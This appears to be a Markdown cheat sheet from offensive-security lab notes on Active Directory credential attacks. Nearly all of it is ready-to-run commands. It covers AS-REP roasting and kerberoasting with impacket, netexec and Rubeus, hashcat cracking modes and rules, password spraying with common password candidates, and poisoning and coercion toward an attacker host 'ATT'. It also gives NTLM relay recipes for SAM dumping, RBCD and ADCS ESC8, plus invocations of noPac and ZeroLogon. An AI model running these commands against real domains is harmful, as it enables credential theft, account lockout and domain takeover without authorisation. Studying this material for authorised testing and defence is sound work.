# Kerberos and credential attacks

> **What is going on.** NTLM and Kerberos both prove you know a key derived from the password. *Roasting* = obtaining data encrypted with someone else's key without being them, then guessing the password offline. *Spraying* = guessing online, one password across many users to stay under the lockout. *Relaying* = forwarding a victim's live NTLM login to another server so it logs you in as them. Step-by-step protocol and which step each attack abuses: [00-concepts.md §2](00-concepts.md#2-two-login-protocols); what each kind of secret can do: [§6](00-concepts.md#6-crack-pass-relay-forge--what-a-secret-lets-you-do).

Variables: see [00-methodology.md](00-methodology.md). impacket scripts are written as `GetUserSPNs.py`; on Kali they are `impacket-GetUserSPNs`.

## 1. AS-REP roasting (accounts without pre-authentication)

```bash
GetNPUsers.py $DOM/ -dc-ip $DC -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt   # no creds, need names
GetNPUsers.py $DOM/$U:"$P" -dc-ip $DC -request -format hashcat -outputfile asrep.txt                 # with creds: finds them
nxc ldap $DC -u $U -p "$P" --asreproast asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt        # here: extract ~/SecLists/Passwords/Leaked-Databases/rockyou.txt.tar.gz first
# Windows: .\Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt
```

You have `GenericWrite`/`GenericAll` on a user → set "no preauth" yourself, roast, unset (targeted AS-REP roast):
`bloodyAD -d $DOM -u $U -p "$P" --host $DC add uac <victim> -f DONT_REQ_PREAUTH`.

## 2. Kerberoasting (accounts with an SPN)

```bash
GetUserSPNs.py $DOM/$U:"$P" -dc-ip $DC -request -outputfile kerb.txt
GetUserSPNs.py $DOM/$U -hashes :$H -dc-ip $DC -request
nxc ldap $DC -u $U -p "$P" --kerberoasting kerb.txt
hashcat -m 13100 kerb.txt rockyou.txt          # RC4 (etype 23)     -m 19700 for AES256 (etype 18), 19600 for AES128
# Windows: .\Rubeus.exe kerberoast /nowrap /outfile:kerb.txt
```

- **Targeted kerberoast**: write access to a user → add an SPN, roast, remove:
  `targetedKerberoast.py -d $DOM -u $U -p "$P" --dc-ip $DC` (does all three for every writable user).
- **Without any password**: an AS-REP-roastable account can request service tickets for others:
  `GetUserSPNs.py -no-preauth <asrep_user> -usersfile users.txt -dc-host $DC $DOM/`.
- Computer accounts (`HOST$`) have random 120-char passwords: do not waste time. gMSA: same.

## 3. Cracking reference

| Hash | Looks like | hashcat `-m` |
|---|---|---|
| NT (NTLM) | 32 hex | 1000 |
| LM | 32 hex (`aad3b435…` = empty) | 3000 |
| NetNTLMv1 | `user::dom:lm:nt:challenge` | 5500 |
| NetNTLMv2 | `user::dom:challenge:hmac:blob` | 5600 |
| AS-REP | `$krb5asrep$23$…` | 18200 |
| TGS (kerberoast) RC4 / AES128 / AES256 | `$krb5tgs$23$` / `$17$` / `$18$` | 13100 / 19600 / 19700 |
| DCC2 (cached domain logon) | `$DCC2$10240#user#hash` | 2100 |
| Kerberos pre-auth (captured AS-REQ) | `$krb5pa$18$…` | 19900 |
| KeePass | `keepass2john x.kdbx` → `$keepass$…` | 13400 |
| timeroast (computer acct) | `$sntp-ms$…` | 31300 |
| IPMI RAKP | `user:hex…` | 7300 |

Mode numbers checked against the installed hashcat 7.1.2.

```bash
hashcat -m 13100 h.txt rockyou.txt -r /usr/share/doc/hashcat/rules/best66.rule      # hashcat 7 renamed best64 → best66
hashcat -m 1000 h.txt rockyou.txt -r OneRuleToRuleThemAll.rule
hashcat -m 1000 h.txt -a 3 '?u?l?l?l?l?l?d?d?s'                  # mask: Capital + 5 lower + 2 digits + symbol
hashcat -m 5600 h.txt custom.txt --username --show
```

Custom wordlist beats rockyou in labs: company name, usernames, seasons + year, city, product names →
`hashcat --stdout base.txt -r /usr/share/doc/hashcat/rules/best66.rule > custom.txt`.

## 4. Password spraying

```bash
nxc smb $DC -u $U -p "$P" --pass-pol                                   # lockout threshold + observation window FIRST
nxc smb $DC -u users.txt -p 'Winter2026!' --continue-on-success
nxc smb $DC -u users.txt -p users.txt --no-bruteforce --continue-on-success     # user = password
kerbrute passwordspray -d $DOM --dc $DC users.txt 'Winter2026!'       # Kerberos pre-auth: quieter, no 4625
nxc ldap $DC -u users.txt -p pass.txt --continue-on-success
```

- One password per window, below the threshold. Threshold 0 = no lockout → brute freely.
- Candidates: `<Season><Year>!`, `<Company>123!`, `Welcome1`, `Password1`, `P@ssw0rd`, `Changeme123`, month+year, the password you already cracked with small mutations.
- Every newly found password → spray it on all users (reuse) and on local accounts of every host: `nxc smb hosts.txt -u administrator -p "$P" --local-auth`.

## 5. Poisoning, coercion, relay

**Capture** (needs victims on your L2 segment or a way to make a host connect to you):

```bash
sudo responder -I tun0                       # LLMNR/NBT-NS/mDNS poisoning → NetNTLMv2 → hashcat 5600
sudo responder -I tun0 -A                    # analyse only
```

Force an authentication to you instead of waiting:

| Trigger | How |
|---|---|
| MSSQL | `EXEC xp_dirtree '\\ATT\s'` · `xp_fileexist` · `xp_subdirs` |
| Web app with SSRF / file path input / XXE / PDF generator | `\\ATT\s\x` or `file://ATT/s` |
| Writable share | `.lnk` / `.scf` / `.url` / `.library-ms` with a UNC icon path |
| Authenticated coercion of a machine account | `PetitPotam.py -u $U -p "$P" -d $DOM ATT $T` · `printerbug.py $DOM/$U:"$P"@$T ATT` · `coercer coerce -u $U -p "$P" -d $DOM -l ATT -t $T` |
| IPv6 | `mitm6 -d $DOM` (DHCPv6 → you become DNS → WPAD auth) |

**Relay** (use the auth instead of cracking; the relayed account must have rights on the target):

```bash
# turn SMB and HTTP off in Responder.conf when Responder and ntlmrelayx run together
ntlmrelayx.py -tf relay.txt -smb2support                               # SMB → SMB (target without signing): dumps SAM if admin
ntlmrelayx.py -tf relay.txt -smb2support -socks                        # keep sessions, use via proxychains
ntlmrelayx.py -t ldap://$DC --delegate-access --escalate-user $U       # → RBCD on the relayed computer / DCSync rights
ntlmrelayx.py -t ldaps://$DC --shadow-credentials --shadow-target 'VICTIM$'
ntlmrelayx.py -t http://ca.$DOM/certsrv/certfnsh.asp -smb2support --adcs --template DomainController   # ESC8
```

Rules: SMB → SMB needs signing **off** on the target (DCs sign by default). SMB → LDAP is blocked by signing negotiation unless the
client drops it (use HTTP/WebDAV coercion instead: `…@80/x` paths, WebClient service running). LDAP channel binding/signing enforced → relay to LDAP fails; ADCS HTTP (ESC8) often still works.
You cannot relay a machine's auth back to itself.

## 6. Tickets by hand

```bash
getTGT.py $DOM/$U:"$P" -dc-ip $DC            # → $U.ccache
getTGT.py $DOM/$U -hashes :$H -dc-ip $DC     # overpass-the-hash
getTGT.py $DOM/$U -aesKey <aes256> -dc-ip $DC
export KRB5CCNAME=$PWD/$U.ccache; klist
nxc smb dc01.$DOM -k --use-kcache;  psexec.py -k -no-pass $DOM/$U@dc01.$DOM
ticketConverter.py t.kirbi t.ccache          # Rubeus/mimikatz .kirbi ↔ ccache
describeTicket.py t.ccache
```

```powershell
.\Rubeus.exe asktgt /user:u /rc4:<nt> /ptt        # overpass-the-hash
.\Rubeus.exe asktgt /user:u /certificate:c.pfx /ptt /getcredentials
.\Rubeus.exe triage;  .\Rubeus.exe dump /nowrap   # tickets on this host (admin)
.\Rubeus.exe ptt /ticket:<base64>
.\Rubeus.exe monitor /interval:5 /nowrap          # wait for TGTs on an unconstrained host
klist;  klist purge
```

## 7. Old-DC shortcuts (know the cost)

| Bug | Condition | Note |
|---|---|---|
| noPac (CVE-2021-42278/42287) | unpatched DC (Nov 2021), MachineAccountQuota > 0 | `noPac.py $DOM/$U:"$P" -dc-ip $DC -dc-host dc01 -shell --impersonate administrator` → DA from any user |
| ZeroLogon (CVE-2020-1472) | unpatched DC (Aug 2020), no creds | sets the DC machine password to empty — **breaks the domain until restored**; only when the lab is yours/resettable |
| PrintNightmare (CVE-2021-1675/34527) | spooler on, unpatched | SYSTEM on the target from a domain user |
| PetitPotam unauthenticated (CVE-2021-36942) | unpatched | coercion with no creds → relay to ADCS |
| MS14-068 | 2012 R2 and older, unpatched | forge PAC → DA |
| Certifried (CVE-2022-26923) | ADCS, unpatched May 2022 | see [04-adcs.md](04-adcs.md) |
| Timeroast | any DC | `timeroast.py $DC` → crack computer-account hashes (weak only for pre-2000 / manually set passwords) |
